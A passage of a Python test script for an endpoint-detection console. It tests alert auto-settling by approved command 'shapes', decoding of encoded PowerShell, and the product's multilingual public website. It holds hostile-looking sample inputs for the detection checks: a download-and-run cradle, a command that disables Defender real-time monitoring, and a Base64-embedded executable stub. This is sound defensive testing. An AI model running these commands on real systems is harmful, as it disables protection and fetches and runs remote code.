          and KN.decide(s, jq_row.id, "maybe", "smoke") is None,
          "a shape that was judged bad cannot be approved for everybody; neither an unknown one, nor with an unknown word")
    listed = KN.listing(s)
    check(any(x["id"] == jq_row.id and x["person"] >= 1 and x["tenants"] == 1 and "jquery" in x["thing"] and x["can_wide"] for x in listed)
          and not any("台帳の団体" in str(x) or "taro" in str(x) or "hanako" in str(x) for x in listed),
          "the operator's list: shapes and counts, no organization and no user's name")
    check(KN.decide(s, jq_row.id, "ok", "smoke", wide=True, days=30) is not None, "the operator approves one, for every file name of its kind in its folder")
other_js = dict(Image=WORD, Signer="Microsoft Corporation", TargetFilename=cache("yamada", "Q1W2E3R4", "knockout-3.4.2[1].js"))
k_send(kn(**other_js), auth=D_AUTH)
with SessionLocal() as s:
    other = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    check((other.status, other.resolution, other.resolve_note) == ("resolved", "known", KN.NOTE_ALL),
          "after that, in another organization, a script nobody there has seen in that folder is stored as settled")
k_send(kn(**{**other_js, "TargetFilename": cache("yamada", "Q1W2E3R4", "upd[1].exe")}), kn(**{**other_js, "Signer": ""}), auth=D_AUTH)
with SessionLocal() as s:
    two = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).limit(2).all()
    check(all((a.status, a.resolution) == ("open", "") for a in two), "...but not a program in that folder, and not an unsigned program")
# judged bad somewhere: the approval is taken back until the operator looks again
with SessionLocal() as s:
    bad_one = s.query(Alert).filter(Alert.agent_id == d_id, Alert.resolution == "known").order_by(Alert.id.desc()).first().id
post(SOLO, f"/alerts/{bad_one}/reopen", f"/alerts/{bad_one}")
k_send(kn(**{**other_js, "TargetFilename": cache("yamada", "Q1W2E3R4", "purify.min[1].js")}), auth=D_AUTH)
with SessionLocal() as s:
    after = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    jq_row = s.query(KnownShape).filter(KnownShape.key == s3.key).one()
    check((after.status, after.resolution) == ("open", "") and (jq_row.state, jq_row.wide_ok) == ("", 0) and "taken back" in jq_row.decided_by,
          "somebody puts one of them back: the approval for everybody is taken back, and the next one waits")
    check(KN.decide(s, jq_row.id, "no", "smoke") is not None, "the operator says no to a shape")
k_send(kn(**jq))
check(k_rows()[-1][1:3] == ("open", ""), "...and then even the organization that judged it fine is asked again")
check(KN.main(["list", "--all"]) == 0 and KN.main(["undo", str(10 ** 9)]) == 1, "the operator's command lists and refuses what cannot be")

# a rule taken in from Sigma never sees who signed what: for those alone, the operator can settle
# "this rule + this program, started by that signed program", whatever the command
KO = "sigma_5cddf373-ef00-4112-ad72-960ac29bac34"
CMD_EXE = "\\Device\\HarddiskVolume3\\Windows\\System32\\cmd.exe"
def by_node(line='cmd.exe /q /d /s /c "chcp 65001 >nul & pwsh -c ls"', **more):
    return by_claude(**{"signer": "Microsoft Windows", "Image": CMD_EXE, "CommandLine": line, **more})
n1 = KN.of(KO, "low", by_node())
n2 = KN.of(KO, "low", by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & git status"', parent=CLAUDE1.replace("2.1.300", "2.1.355")))
check(n1 is not None and n1.key != n2.key and n1.wide and n1.wide == n2.wide and not n1.is_file,
      "a command of a rule from Sigma, started by a signed program: every command is another shape, but they can be settled together")
check(not KN.of(KO, "low", by_node(parent="C:\\Windows\\explorer.exe", psigner="Microsoft Windows")).wide
      and not KN.of(KO, "low", by_node(parent=CMD_EXE, psigner="Microsoft Windows")).wide
      and not KN.of(KO, "low", by_node(ParentSpoofed="true")).wide
      and KN.of(KO, "low", by_node(psigner="")) is None
      and KN.of(KO, "low", by_node(psigner="Somebody Else Ltd")).wide != n1.wide
      and KN.of(KO, "low", by_node(Image=PWSH, signer="Microsoft Corporation")).wide != n1.wide
      and KN.of("ps_encoded", "medium", by_node()).wide not in ("", n1.wide) and not KN.of("proc_download_run", "low", by_node()).wide,
      "...not when a part of Windows started it, not when the PC says the starter is not the real one, not without a signature; "
      "another signer, another program or another rule is another thing; a rule of our own that only records is never widened")
k_send(kn(KO, "low", "process_creation", **by_node()))
ko_first = k_rows()[-1]
check(ko_first[1:3] == ("open", ""), "the first one waits, like any other")
post(KT, f"/alerts/{ko_first[0]}/resolve", f"/alerts/{ko_first[0]}", resolution="benign")
k_send(kn(KO, "low", "process_creation", **by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & git status"')))
check(k_rows()[-1][1:3] == ("open", ""), "a person's word settles that very command only: the next command waits, even in the same organization")
with SessionLocal() as s:
    ko_row = s.query(KnownShape).filter(KnownShape.key == n1.key).one()
    listed = [x for x in KN.listing(s) if x["id"] == ko_row.id]
    check(listed and listed[0]["can_wide"] and listed[0]["starter"] == "claude.exe" and listed[0]["starter_signer"] == "Anthropic, PBC"
          and "chcp" not in str(listed[0]), "the operator's list says which program started it and who signed that, and never the command")
    check(KN.decide(s, ko_row.id, "ok", "smoke", wide=True, days=90) is not None, "the operator approves it for every command of that pair")
ko_d = lambda **more: kn(KO, "low", "process_creation", **more)
k_send(ko_d(**by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & npm test"', parent=CLAUDE1.replace("suzuki", "yamada"))),
       ko_d(**by_node(psigner="Somebody Else Ltd")),
       ko_d(**by_node(parent="C:\\Windows\\explorer.exe", psigner="Microsoft Windows")),
       ko_d(**by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & whoami"', ParentSpoofed="true")),
       ko_d(**by_node(signer="")),
       kn("ps_encoded", "medium", "process_creation", **by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & npm run build"')), auth=D_AUTH)
with SessionLocal() as s:
    got = [(a.status, a.resolution, a.resolve_note) for a in s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).limit(6).all()][::-1]
    check(got[0] == ("resolved", "known", KN.NOTE_ALL), "after that, in another organization, another command by the same pair is stored as settled")
    check(all(g[:2] == ("open", "") for g in got[1:]),
          "...but not from another signer, not when a part of Windows started it, not a spoofed starter, not an unsigned program, not another rule")
    ko_known = s.query(Alert).filter(Alert.agent_id == d_id, Alert.resolution == "known", Alert.rule_id == KO).order_by(Alert.id.desc()).first().id
post(SOLO, f"/alerts/{ko_known}/reopen", f"/alerts/{ko_known}")
k_send(ko_d(**by_node('cmd.exe /q /d /s /c "chcp 65001 >nul & npm ci"')), auth=D_AUTH)
with SessionLocal() as s:
    after = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    ko_row = s.query(KnownShape).filter(KnownShape.key == n1.key).one()
    check((after.status, after.resolution) == ("open", "") and (ko_row.state, ko_row.wide_ok) == ("", 0) and "taken back" in ko_row.decided_by,
          "somebody puts one of them back: the approval for every command is taken back, and the next one waits")

# the line of starters (an agent from 1.0.2.26 on says what started the starter): a shell is stepped over
BASH = "C:\\Program Files\\Git\\bin\\bash.exe"
def by_shell(line='pwsh -NoProfile -Command "git log"', **more):
    return by_node(line, **{"Image": PWSH, "signer": "Microsoft Corporation", "parent": CMD_EXE, "psigner": "Microsoft Windows",
                            "ParentImage2": CLAUDE1, "ParentSigner2": "Anthropic, PBC", **more})
v1 = KN.of(KO, "low", by_shell())
v_direct = KN.of(KO, "low", by_node(Image=PWSH, signer="Microsoft Corporation"))
v3 = KN.of(KO, "low", by_shell(ParentImage2=BASH, ParentSigner2="Johannes Schindelin", ParentImage3=CLAUDE1, ParentSigner3="Anthropic, PBC"))
check(v1.wide and v1.wide == v_direct.wide == v3.wide and (v1.root_name, v1.root_signer) == ("claude.exe", "Anthropic, PBC")
      and v1.place == "via claude.exe (Anthropic, PBC)" and v1.key != KN.of(KO, "low", by_shell(ParentImage2="", ParentSigner2="")).key,
      "a command started through a shell is put down to the program above the shell - one step or two - and that is in its shape")
check(not KN.of(KO, "low", by_shell(ParentImage2="", ParentSigner2="")).wide
      and not KN.of(KO, "low", by_shell(ParentSigner2="")).wide
      and not KN.of(KO, "low", by_shell(parent="C:\\Users\\a\\Downloads\\cmd.exe")).wide
      and not KN.of(KO, "low", by_shell(psigner="")) 
      and not KN.of(KO, "low", by_shell(ParentImage2="C:\\Windows\\explorer.exe", ParentSigner2="Microsoft Windows")).wide
      and not KN.of(KO, "low", by_shell(ParentImage2=BASH, ParentSigner2="Johannes Schindelin")).wide
      and not KN.of(KO, "low", by_shell(ParentSpoofed="true")).wide
      and KN.of(KO, "low", by_shell(ParentImage2="C:\\Users\\a\\tool.exe", ParentSigner2="Somebody Else Ltd")).wide != v1.wide
      and KN.of("ps_encoded", "medium", by_shell()).place.startswith("via claude.exe"),
      "...not when the line ends at the shell (an older agent), a step is unsigned, the shell is in somebody's own folder, Windows is at the top, "
      "there are only shells, or the starter was claimed; another program above is another thing")
with SessionLocal() as s:
    ko_row = s.query(KnownShape).filter(KnownShape.key == n1.key).one()
    check(KN.decide(s, ko_row.id, "ok", "smoke", wide=True) is not None, "the operator looks again and approves (the row itself was never judged bad)")
# (the approval is for cmd.exe put down to Claude: here Claude starts pwsh, and pwsh starts that cmd.exe)
via_pwsh = dict(Image=CMD_EXE, signer="Microsoft Windows", parent=PWSH, psigner="Microsoft Corporation")
k_send(ko_d(**by_shell('cmd.exe /q /d /s /c "chcp 65001 >nul & npm outdated"', **via_pwsh)),
       ko_d(**by_shell('cmd.exe /q /d /s /c "chcp 65001 >nul & npm audit"', **{**via_pwsh, "parent": "C:\\Users\\a\\Downloads\\pwsh.exe"})),
       ko_d(**by_shell('cmd.exe /q /d /s /c "chcp 65001 >nul & npm ls"', **via_pwsh, ParentImage2="", ParentSigner2="")), auth=D_AUTH)
with SessionLocal() as s:
    got = [(a.status, a.resolution) for a in s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).limit(3).all()][::-1]
    check(got == [("resolved", "known"), ("open", ""), ("open", "")],
          "what Claude started through pwsh is settled by the approval for Claude; through a pwsh from Downloads, or with no line above the shell, it waits")
    via = [x for x in KN.listing(s, every=True) if "元の起動元 claude.exe (Anthropic, PBC)" in x["thing"]]
    check(via and via[0]["starter"] == "pwsh.exe" and "npm" not in str(via), "the operator's list says which program a command through a shell is put down to")
# --- a rule of our own that reads the command (「中身を隠した命令」): settled with nobody pressing anything,
# for a calm command, when the operator approved the kind. The kind is counted as it arrives.
ZED = "C:\\Program Files\\Zed\\zed.exe"
def enc_by(script, **more):
    return by_shell("pwsh -NoProfile -NonInteractive -EncodedCommand " + enc16(script), **{"ParentImage2": ZED, "ParentSigner2": "Zed Industries, Inc.", **more})
def ps_enc(script, level="medium", rule="ps_encoded", **more):
    return kn(rule, level, "process_creation", **enc_by(script, **more))
e1, e2, e_bad = (KN.of("ps_encoded", "medium", enc_by(x)) for x in ("Get-ChildItem C:\\work", "git status", CRADLE))
blob = base64.b64encode(b"".join(hashlib.sha256(bytes([i])).digest() for i in range(6))).decode()
long_cmd = ("pwsh -NoProfile -EncodedCommand " + enc16("Write-Output 'preamble'; " * 60))[:2048]
check(e1.kind and e1.kind == e2.kind and e1.wide == e2.wide and e1.key != e2.key and (e1.root_name, e1.root_signer) == ("zed.exe", "Zed Industries, Inc.")
      and not e_bad.kind and not e_bad.wide
      and not KN.of("ps_encoded", "medium", enc_by("x", CommandLine="pwsh -NoProfile -EncodedCommand " + blob)).kind
      and not KN.of("ps_encoded_hidden", "high", enc_by("git status")).kind and not KN.of("ps_note", "low", enc_by("git status")).kind
      and not KN.of("ps_encoded", "medium", enc_by("git status", ParentSigner2="")).kind
      and KN.of("ps_encoded", "medium", enc_by("git status", ParentSigner2="Somebody Else Ltd")).kind != e1.kind
      and KN.of("ps_encoded", "medium", enc_by("x", CommandLine=long_cmd)).kind == e1.kind,
      "a rule of our own of the 確認 kind: every calm command by one program put down to another is one kind. Not a command that fetches "
      "and runs, not one with a part that cannot be read, not a 重要 one, not without the starter's signature; a long command is judged by what the PC kept of it")
check(decode.does({"CommandLine": "pwsh -enc " + enc16(CRADLE)}) == ["fetch", "run"] and decode.calm({"CommandLine": "pwsh -c ls"})
      and not decode.calm({"CommandLine": "pwsh -c \"Set-MpPreference -DisableRealtimeMonitoring 1\""}) and not decode.calm(None),
      "what a command is seen to do is looked for in the unpacked parts too")
k_send(ps_enc("Get-ChildItem C:\\work"), ps_enc("git status"), ps_enc(CRADLE))
with SessionLocal() as s:
    kind = s.query(KnownShape).filter(KnownShape.key == e1.kind).one()
    listed = KN.listing(s)
    mine = [x for x in listed if x["id"] == kind.id]
    check((kind.name, kind.seen, kind.tenants, kind.starter_name, kind.starter_signer, kind.state, kind.wide) == ("cmd:*", 2, 1, "zed.exe", "Zed Industries, Inc.", "", e1.wide)
          and all(r[1:3] == ("open", "") for r in k_rows()[-3:]),
          "the kind has a row from the first arrival, counting how many arrived (the one that fetches and runs is not of the kind); nothing is settled yet")
    check(listed[0]["kind"] and mine and mine[0]["seen"] == 2 and "危ない動きが見える命令は含みません" in mine[0]["thing"]
          and not any(w in str(mine) for w in ("Get-ChildItem", "git status", enc16("git status")[:20])) and KN.main(["list"]) == 0,
          "the operator's list has the kinds first, with how many arrived and never a command, before anybody judged anything")
    done = KN.decide(s, kind.id, "ok", "smoke", days=90)
    check(done is not None and (done.state, done.wide_ok) == ("ok", 1), "the operator approves the kind (a kind is always wide)")
k_send(ps_enc("npm test"), ps_enc(CRADLE), ps_enc("npm test", ParentSigner2="Somebody Else Ltd"), ps_enc("npm test", ParentSpoofed="true"),
       ps_enc("npm test", rule="ps_encoded_other"), ps_enc("x", CommandLine=long_cmd), auth=D_AUTH)
with SessionLocal() as s:
    got = [(a.status, a.resolution, a.resolve_note) for a in s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).limit(6).all()][::-1]
    kind = s.query(KnownShape).filter(KnownShape.key == e1.kind).one()
    check(got[0] == got[5] == ("resolved", "known", KN.NOTE_ALL) and (kind.seen, kind.tenants, kind.auto) == (4, 2, 2),
          "after that, in another organization, a calm command of the kind is stored as settled - nobody there pressed anything")
    check(all(g[:2] == ("open", "") for g in got[1:5]),
          "...but not the command that fetches and runs, not another signer above, not a claimed starter, not another rule")
    e_known = s.query(Alert).filter(Alert.agent_id == d_id, Alert.resolution == "known", Alert.rule_id == "ps_encoded").order_by(Alert.id).first().id
page = visible(SOLO.get(f"/alerts/{e_known}").text)
check("自動で対応済みにしました" in page and "sheepdog DB にある、問題のない動きの形です" in page, "its page says how it was settled, and it can be put back")
# a record made before the note was reworded holds the old words: the page says the new ones
with SessionLocal() as s:
    s.get(Alert, e_known).resolve_note = KN.NOTE_ALL_BEFORE
    s.commit()
page = visible(SOLO.get(f"/alerts/{e_known}").text)
check(KN.NOTE_ALL in page and "元の判断: sheepdog DB" in page and "運営" not in page, "a record with the old words of the note is shown with the new ones, and still by whose word")
post(SOLO, f"/alerts/{e_known}/reopen", f"/alerts/{e_known}")
k_send(ps_enc("npm ci"), auth=D_AUTH)
with SessionLocal() as s:
    kind = s.query(KnownShape).filter(KnownShape.key == e1.kind).one()
    kst = s.query(ShapeTenant).filter(ShapeTenant.shape_id == kind.id, ShapeTenant.tenant_id == s.get(Agent, d_id).tenant_id).one()
    after = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    check((after.status, after.resolution) == ("open", "") and (kind.state, kind.wide_ok, kind.bad, kst.bad) == ("", 0, 1, 1),
          "somebody puts one of the kind back: the approval is taken back for everybody until the operator has looked")
    check(KN.decide(s, kind.id, "ok", "smoke") is not None, "the operator looks and approves the kind again")
k_send(ps_enc("npm outdated"), auth=D_AUTH)
k_send(ps_enc("npm outdated"))
with SessionLocal() as s:
    there = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    check((there.status, there.resolution, there.resolve_note) == ("resolved", "known", KN.NOTE_ALL) and k_rows()[-1][1:] == ("resolved", "known", KN.NOTE_ALL),
          "...and it settles the kind again, everywhere")
# --- the whole of a long command: an agent from 1.0.2.27 on reads all of it for a detection (up to 32 KB) and
# says whether that was all (CommandLineCut); before, a PC kept the first 511 letters
pad = "Write-Output 'step'; " * 400
whole_ok = "pwsh -NoProfile -NonInteractive -EncodedCommand " + enc16(pad + "Get-ChildItem C:\\work")
whole_bad = "pwsh -NoProfile -NonInteractive -EncodedCommand " + enc16(pad + CRADLE)
f_first = enc_by("x", CommandLine=whole_bad[:511])
f_bad = enc_by("x", CommandLine=whole_bad, CommandLineCut="false")
f_ok = enc_by("x", CommandLine=whole_ok, CommandLineCut="false")
def enc_part(fields):
    return [l for _, d in decode.of_fields(fields) for l in d.layers if l.how == decode.HOW_ENC][0]
check(len(whole_bad) > 20000 and decode.record_cut(whole_bad[:511]) and decode.record_cut("x" * 2047) and not decode.record_cut(whole_bad)
      and not decode.record_cut("x" * 300),
      "a record as long as a PC keeps at most (511 letters from the kernel sensor, 2,047 from Sysmon) is taken for a beginning")
check(enc_part(f_first).cut and "DownloadString" not in enc_part(f_first).text and not enc_part(f_bad).cut and enc_part(f_bad).text.endswith("a.ps1')")
      and enc_part({**f_ok, "CommandLineCut": "true"}).cut and not enc_part(enc_by("x", CommandLine=whole_ok[:511], CommandLineCut="false")).text.endswith("\ufffd"),
      "where the PC says that it sent all of a command, all of it is unpacked and nothing is taken for missing; where it says there was more, the end is")
check(decode.calm(f_first) and not decode.calm(f_bad) and decode.calm(f_ok)
      and KN.of("ps_encoded", "medium", f_first).kind == e1.kind == KN.of("ps_encoded", "medium", f_ok).kind and not KN.of("ps_encoded", "medium", f_bad).kind,
      "a command that fetches and runs after 8,000 letters of nothing: its beginning looked calm, the whole of it does not - it is not of the kind any more")
# (a tool's own wrapping turns a short piece of Base64 back - a folder's name, say - before the work: that alone is not "running")
wrap = "$d = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + base64.b64encode(b"C:\\Users\\a\\work").decode() + "')); Set-Location $d; "
f_wrap = enc_by("x", CommandLine="pwsh -NoProfile -EncodedCommand " + enc16(wrap + pad + "git status"), CommandLineCut="false")
f_wrap_run = enc_by("x", CommandLine="pwsh -NoProfile -EncodedCommand " + enc16(wrap + pad + "iex $d"), CommandLineCut="false")
f_wrap_exe = enc_by("x", CommandLine="pwsh -NoProfile -EncodedCommand " + enc16(
    "[IO.File]::WriteAllBytes('a.exe', [Convert]::FromBase64String('" + base64.b64encode(b"MZ\x90\x00" + b"\x00" * 60 + b"This program cannot be run in DOS mode" + b"\x00" * 40).decode() + "'))"), CommandLineCut="false")
f_wrap_dark = enc_by("x", CommandLine="pwsh -NoProfile -EncodedCommand " + enc16("$x = [Convert]::FromBase64String('" + blob + "')"), CommandLineCut="false")
check("run" in decode.does(f_wrap) and decode.calm(f_wrap) and KN.of("ps_encoded", "medium", f_wrap).kind == e1.kind
      and not decode.calm(f_wrap_run) and not decode.calm(f_wrap_exe) and not decode.calm(f_wrap_dark),
      "turning a piece of Base64 back into text is not running it: calm where what stood in it can be read and nothing runs it; "
      "not where it is run, holds a program, or cannot be read")
k_send(kn("ps_encoded", "medium", "process_creation", **f_ok), kn("ps_encoded", "medium", "process_creation", **f_bad))
with SessionLocal() as s:
    kept = _json.loads(s.get(Alert, k_rows()[-1][0]).fields_json)
check(k_rows()[-2][1:] == ("resolved", "known", KN.NOTE_ALL) and k_rows()[-1][1:3] == ("open", "")
      and kept["CommandLine"] == whole_bad and kept["CommandLineCut"] == "false" and "Truncated" not in kept,
      "sent whole: the calm one is settled by the approved kind, the other waits for a person; the whole command is kept")
page = KT.get(f"/alerts/{k_rows()[-1][0]}").text
check(f"[+{len(whole_bad) - 2000:,}]" in page and "DownloadString" in page and "記録が途中で切れている" not in page,
      "its page shows the beginning of the command as it was written and how much more there is, and all of it unpacked")
k_send(kn("ps_encoded", "medium", "process_creation", **enc_by("x", CommandLine="pwsh -c " + '"' * 40000, CommandLineCut="false")),
       kn("ps_encoded", "medium", "process_creation", **enc_by("x", CommandLine="pwsh -c " + "あ" * 30000, CommandLineCut="false")),
       kn("ps_encoded", "medium", "process_creation", **enc_by("x", CommandLine="pwsh -c " + "あ" * 10900, CommandLineCut="false")))
with SessionLocal() as s:
    texts = [s.get(Alert, r[0]).fields_json for r in k_rows()[-3:]]
kept = [_json.loads(t) for t in texts]
check(all(len(t.encode("utf-8")) <= 65000 for t in texts) and [k["CommandLineCut"] for k in kept] == ["true", "true", "false"]
      and [k.get("Truncated") for k in kept] == ["true", "true", None] and len(kept[0]["CommandLine"]) == 24000 and len(kept[1]["CommandLine"]) == 16000
      and all(k["ParentSigner2"] == "Zed Industries, Inc." for k in kept),
      "a command that does not fit the place it is kept in (every letter written as two, or as three bytes): its end goes, the alert says that it "
      "is cut, and the fields after it stay; 32 KB of it fit")
with SessionLocal() as s:       # leave nothing behind for the checks after this
    s.query(Alert).filter(Alert.agent_id.in_([d_id]), Alert.rule_id.in_(["ps_encoded", "ps_encoded_other"]), Alert.fields_json.like("%zed.exe%")).delete(synchronize_session=False)
    s.query(Alert).filter(Alert.tenant_id == k_tid, Alert.rule_id == "ps_encoded", Alert.fields_json.like("%zed.exe%")).delete(synchronize_session=False)
    s.commit()
with SessionLocal() as s:       # leave nothing behind for the checks after this
    s.query(Alert).filter(Alert.agent_id == d_id, Alert.rule_id.in_(["office_drops_executable", KO])).delete()
    s.query(Alert).filter(Alert.agent_id == d_id, Alert.rule_id == "ps_encoded", Alert.fields_json.like("%npm run build%")).delete()
    s.commit()

# --- the home page: for who is not signed in; the same address is the console for who is
r = TestClient(app).get("/", follow_redirects=False)
page = visible(r.text)
check(r.status_code == 200 and "パソコンの不審な動きを見つけて" in page and "集めないもの" in page and 'href="/signup"' in r.text and 'href="/login"' in r.text
      and 'href="/terms"' in r.text and 'href="/legal"' in r.text and not [w for w in JARGON if w in page],
      "the first page is open without a login, in plain words, and leads to registering and logging in")
check("set-cookie" not in r.headers, "...and somebody who only reads it gets no cookie")
check("ソースコード" not in page and "標準プラン" not in page, "...it speaks of the source and of the plan only where there is a page for one and the other is sold")
settings.source_url = "https://example.org/sheepdog/"
r = TestClient(app).get("/")
check('href="https://example.org/sheepdog/"' in r.text and "MIT ライセンス" in visible(r.text), "...with SHEEPDOG_SOURCE_URL it leads to the page about the source")
settings.source_url = ""
for _l in ("ja", "en", "ko"):
    _r = TestClient(app, lang=_l).get("/")
    _film = re.search(r'poster="(/site/demo-[a-z]+)\.webp.*?<source src="(/site/demo-[a-z]+)\.mp4', _r.text)
    _part = A.get(_film.group(2) + ".mp4", headers={"Range": "bytes=0-99"})
    check(_film.group(1) == _film.group(2) == f"/site/demo-{_l}" and f'<html lang="{_l}">' in _r.text and A.get(_film.group(1) + ".webp").headers["content-type"] == "image/webp"
          and _part.status_code == 206 and _part.headers["content-type"] == "video/mp4" and len(_part.content) == 100 and A.get(f"/site/home-{_l}.webp").status_code == 200,
          f"...in {_l}, with the film in that language, handed out in the parts a browser asks for")
check("登録せずにダウンロード" not in page, "...nor of a download where there is none")
settings.download_url = "https://example.org/sheepdog-setup.exe"
r = TestClient(app).get("/")
check(r.text.count('href="https://example.org/sheepdog-setup.exe"') == 3 and "登録しないで使う" in visible(r.text) and "set-cookie" not in r.headers,
      "...with SHEEPDOG_DOWNLOAD_URL the installer can be had without registering")
settings.download_url = ""

# one head with one menu on every page for who is not signed in, and what a search engine is told
_was, settings.public_url = settings.public_url, "https://console.example.org"
_open = {p: TestClient(app).get(p, follow_redirects=False).text for p in ("/", "/terms", "/legal", "/signup", "/login")}
_menu = {re.search(r'<nav class="fmenu".*?</nav>', t, re.S).group(0) for t in _open.values()}
check(len(_menu) == 1 and all(t.count('class="fbar"') == t.count('<footer class="ffoot">') == t.count("<h1") == 1 for t in _open.values()),
      "the pages for everybody have the same head, menu and foot, and one heading each")
check(all(f'id="{i}"' in _open["/"] for i in re.findall(r'href="/#(\w+)"', _menu.pop())), "...and every entry of the menu is on the home page")
for p in ("/", "/terms", "/legal", "/signup"):
    check('name="description"' in _open[p] and f'<link rel="canonical" href="https://console.example.org{p}">' in _open[p] and "noindex" not in _open[p],
          f"a search engine may show {p}, and is told what it is about")
check("noindex" in _open["/login"] and "canonical" not in _open["/login"] and "hreflang" not in _open["/legal"] and "noindex" not in A.get("/").text,
      "...not the login page; the page of Japanese law is in one language")
check(all(_open[p].count('rel="alternate" hreflang=') == 4 for p in ("/", "/terms", "/signup")), "the others name an address for each language")
r = TestClient(app).get("/terms?lang=ko")
check('<html lang="ko">' in r.text and 'canonical" href="https://console.example.org/terms?lang=ko"' in r.text, "...which is in that language, whatever the browser asks for")
r = TestClient(app, lang="en").get("/terms")
check('<html lang="en">' in r.text and 'canonical" href="https://console.example.org/terms?lang=en"' in r.text, "...the address without a language, read in English, names the English one as its own")
_bot = {p: TestClient(app, lang="").get(p).text for p in ("/", "/terms", "/manual", "/edr", "/?lang=en", "/edr?lang=en", "/login")}      # a search engine: it names no language
check(all('<html lang="ja">' in _bot[p] and f'hreflang="ja" href="https://console.example.org{p}"' in _bot[p] and f'hreflang="x-default" href="https://console.example.org{p}?lang=en"' in _bot[p]
          and f'canonical" href="https://console.example.org{p}"' in _bot[p] for p in ("/", "/terms", "/manual", "/edr")) and '<html lang="en">' in _bot["/login"],
      "who names no language is shown the pages for everybody in Japanese, at the address without one")
check('<html lang="en">' in TestClient(app, lang="fr").get("/").text, "...a browser with a language we do not have still gets English")
_own = lambda t: {h for h in re.findall(r'href="(/[^"]*)"', t) if not h.startswith(("/static/", "/site/", "/login", "/legal"))}      # noqa: E731
check(all(_own(_bot[p]) and all("?lang=en" in h for h in _own(_bot[p])) for p in ("/?lang=en", "/edr?lang=en")) and not [h for h in _own(_bot["/"]) if "lang=" in h],
      "...and who came by an address with a language stays in it")
check('<html lang="ja">' in TestClient(app).get("/terms?lang=xx").text and '<html lang="ja">' in TestClient(app).get("/login?lang=ko").text, "...an unknown language, or another page: as before")
_ld = _json.loads(re.search(r'<script type="application/ld\+json">(.*?)</script>', _open["/"], re.S).group(1))
check(_ld["@type"] == "SoftwareApplication" and _ld["url"] == "https://console.example.org/" and '"WebSite"' in _open["/"], "the home page says in the common form what sheepdog is")
r = TestClient(app).get("/sitemap.xml")
import xml.etree.ElementTree as _ET
_loc = [e.text for e in _ET.fromstring(r.text).iter("{http://www.sitemaps.org/schemas/sitemap/0.9}loc")]
check(len(_loc) == len(set(_loc)) == 1 + 3 * len(i18n.open_pages()) and all(TestClient(app).get(u.replace("https://console.example.org", ""), follow_redirects=False).status_code == 200 for u in _loc),
      "the list for search engines holds the pages for everybody, and each of them opens")
check(r.text.count("<lastmod>") == 3 * len(sitefiles.pages()) and "/support-scam</loc><lastmod>20" in r.text, "...with the day each was last changed")
_zip = lambda c, u: c.get(u).headers.get("content-encoding")      # noqa: E731
check(all(_zip(TestClient(app), u) == "gzip" for u in ("/", "/edr?lang=en", "/terms", "/sitemap.xml", "/static/app.css", "/static/app.js", "/site/site.css"))
      and not any(_zip(TestClient(app), u) for u in ("/signup", "/login", "/healthz", "/site/og-ja.png", "/site/demo-ja.mp4")) and not any(_zip(A, u) for u in ("/", "/terms", "/pcs")),
      "the open pages are sent compressed; a form, a film and what somebody signed in sees are not")
# the website is apart from the program (server/site/): its pages, and that a change there needs no restart
_man = {(p["path"], l): TestClient(app).get(p["path"] + "?lang=" + l) for p in sitefiles.pages() for l in ("ja", "en", "ko")}
check(len(_man) == 165 and all(r.status_code == 200 and f'<html lang="{l}">' in r.text and r.text.count("<h1") == 1 and 'class="fbar"' in r.text
                              and "set-cookie" not in r.headers and 'rel="canonical"' in r.text for (_, l), r in _man.items()),
      "the manual and the pages to read open in the three languages, without a cookie, and may be found")
check(all([e["position"] for e in _json.loads(re.search(r'<script type="application/ld\+json">(.*?)</script>', r.text, re.S).group(1))["itemListElement"]][:2] == [1, 2] for r in _man.values()),
      "...each says where it is on the website")
check(all(A.get(u).headers["content-type"] == t for u, t in (("/site/icon.svg", "image/svg+xml"), *((f"/site/og-{l}.png", "image/png") for l in ("ja", "en", "ko")))),
      "the icon and the picture for who passes an address on are there")
_dated = [p for p in sitefiles.pages() if p.get("updated")]
check(len(_dated) == len(sitefiles.pages()) and all(f'<time datetime="{p["updated"]}">' in _man[p["path"], l].text and '"dateModified"' in _man[p["path"], l].text for p in _dated for l in ("ja", "en", "ko")),
      "a page to read says when it was changed, for a person and for a search engine")
check(all(TestClient(app).get(h, follow_redirects=False).status_code == 200 for p in _dated for l in ("ja", "en", "ko")
          for h in set(re.findall(r'href="(/[^"#]*)', re.search(r"<article>.*?</article>", _man[p["path"], l].text, re.S).group(0)))),
      "...and every page of ours that it leads to is there")
_ways = {p["path"]: p for p in sitefiles.pages() if p.get("group")}
check(len(_ways) == 30 and all(f'href="{p}?lang={l}"' in _man["/threats", l].text for p in _ways for l in ("ja", "en", "ko")) and all('id="tech"' in _man[p, "ja"].text for p in _ways),
      "the list of the ways of attack leads to all 30 pages, each with its technical half")
check(sum(_man[p, "ja"].text.count("github.com/SigmaHQ/sigma/blob/") for p in _ways) == len({t["title"] for t in _json.loads((pathlib.Path(sitefiles.DIR).parent / "app" / "rule_texts.json").read_text(encoding="utf-8")).values() if t.get("license")}),
      "...every rule from Sigma is on one of them, with its author and where it came from")
_made = pathlib.Path(sitefiles.DIR).parent.parent / "tools" / "threat_pages.py"
if _made.exists():
    import subprocess as _sp
    r = _sp.run([sys.executable, "-X", "utf8", str(_made), "--check"], capture_output=True, text=True, encoding="utf-8")
    check(r.returncode == 0, "...and they are what tools/threat_pages.py writes " + r.stdout[-300:] + r.stderr[-300:])
_pics = {u for r in _man.values() for u in re.findall(r'<img src="(/site/manual/[^"?]+)', r.text)}
check(len(_pics) > 50 and all(TestClient(app).get(u).headers["content-type"] == "image/webp" for u in _pics), "...and every picture in it is there")
